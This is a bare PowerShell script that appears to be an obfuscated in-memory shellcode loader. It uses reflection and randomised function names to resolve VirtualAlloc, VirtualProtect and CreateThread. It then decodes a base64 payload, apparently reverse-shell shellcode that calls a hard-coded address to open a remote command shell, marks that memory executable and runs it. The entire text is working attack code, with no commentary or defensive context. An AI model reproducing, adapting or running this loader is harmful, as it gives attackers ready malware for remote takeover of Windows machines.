$code = '
[DllImport("kernel32.dll")]
public static extern IntPtr VirtualAlloc(IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);

[DllImport("kernel32.dll")]
public static extern IntPtr CreateThread(IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);

[DllImport("msvcrt.dll")]
public static extern IntPtr memset(IntPtr dest, uint src, uint count);';

function f5ldl {
        Param ($byE, $v90Fw)
        $pAs = ([AppDomain]::CurrentDomain.GetAssemblies() | Where-Object { $_.GlobalAssemblyCache -And $_.Location.Split('\\')[-1].Equals('System.dll') }).GetType('Microsoft.Win32.UnsafeNativeMethods')

        return $pAs.GetMethod('GetProcAddress', [Type[]]@([System.Runtime.InteropServices.HandleRef], [String])).Invoke($null, @([System.Runtime.InteropServices.HandleRef](New-Object System.Runtime.InteropServices.HandleRef((New-Object IntPtr), ($pAs.GetMethod('GetModuleHandle')).Invoke($null, @($byE)))), $v90Fw))
}

function wgNG {
        Param (
                [Parameter(Position = 0, Mandatory = $True)] [Type[]] $jrt8,
                [Parameter(Position = 1)] [Type] $t8aMY = [Void]
        )

        $qAm = [AppDomain]::CurrentDomain.DefineDynamicAssembly((New-Object System.Reflection.AssemblyName('ReflectedDelegate')), [System.Reflection.Emit.AssemblyBuilderAccess]::Run).DefineDynamicModule('InMemoryModule', $false).DefineType('MyDelegateType', 'Class, Public, Sealed, AnsiClass, AutoClass', [System.MulticastDelegate])
        $qAm.DefineConstructor('RTSpecialName, HideBySig, Public', [System.Reflection.CallingConventions]::Standard, $jrt8).SetImplementationFlags('Runtime, Managed')
        $qAm.DefineMethod('Invoke', 'Public, HideBySig, NewSlot, Virtual', $t8aMY, $jrt8).SetImplementationFlags('Runtime, Managed')

        return $qAm.CreateType()
}

[Byte[]]$ua = [System.Convert]::FromBase64String("/OiCAAAAYInlMcBki1Awi1IMi1IUi3IoD7dKJjH/rDxhfAIsIMHPDQHH4vJSV4tSEItKPItMEXjjSAHRUYtZIAHTi0kY4zpJizSLAdYx/6zBzw0BxzjgdfYDffg7fSR15FiLWCQB02aLDEuLWBwB04sEiwHQiUQkJFtbYVlaUf/gX19aixLrjV1oMzIAAGh3czJfVGhMdyYH/9W4kAEAACnEVFBoKYBrAP/VUFBQUEBQQFBo6g/f4P/Vl2oFaMCoMgFoAgABu4nmahBWV2iZpXRh/9WFwHQM/04Idexo8LWiVv/VaGNtZACJ41dXVzH2ahJZVuL9ZsdEJDwBAY1EJBDGAERUUFZWVkZWTlZWU1Zoecw/hv/VieBOVkb/MGgIhx1g/9W7zWSfaGimlb2d/9U8BnwKgPvgdQW7RxNyb2oAU//V")
[Uint32]$huo = 0
$uMYZ = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer((f5ldl kernel32.dll VirtualAlloc), (wgNG @([IntPtr], [UInt32], [UInt32], [UInt32]) ([IntPtr]))).Invoke([IntPtr]::Zero, $ua.Length,0x3000, 0x04)

[System.Runtime.InteropServices.Marshal]::Copy($ua, 0, $uMYZ, $ua.length)
if (([System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer((f5ldl kernel32.dll VirtualProtect), (wgNG @([IntPtr], [UIntPtr], [UInt32], [UInt32].MakeByRefType()) ([Bool]))).Invoke($uMYZ, [Uint32]$ua.Length, 0x10, [Ref]$huo)) -eq $true) {
        [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer((f5ldl kernel32.dll FlushInstructionCache), (wgNG @([IntPtr], [IntPtr], [UIntPtr]) ([Bool]))).Invoke([IntPtr](-1), $uMYZ, [UIntPtr]$ua.Length) | Out-Null
        $dzX8d = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer((f5ldl kernel32.dll CreateThread), (wgNG @([IntPtr], [UInt32], [IntPtr], [IntPtr], [UInt32], [IntPtr]) ([IntPtr]))).Invoke([IntPtr]::Zero,0,$uMYZ,[IntPtr]::Zero,0,[IntPtr]::Zero)
        [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer((f5ldl kernel32.dll WaitForSingleObject), (wgNG @([IntPtr], [Int32]))).Invoke($dzX8d,0xffffffff) | Out-Null
}

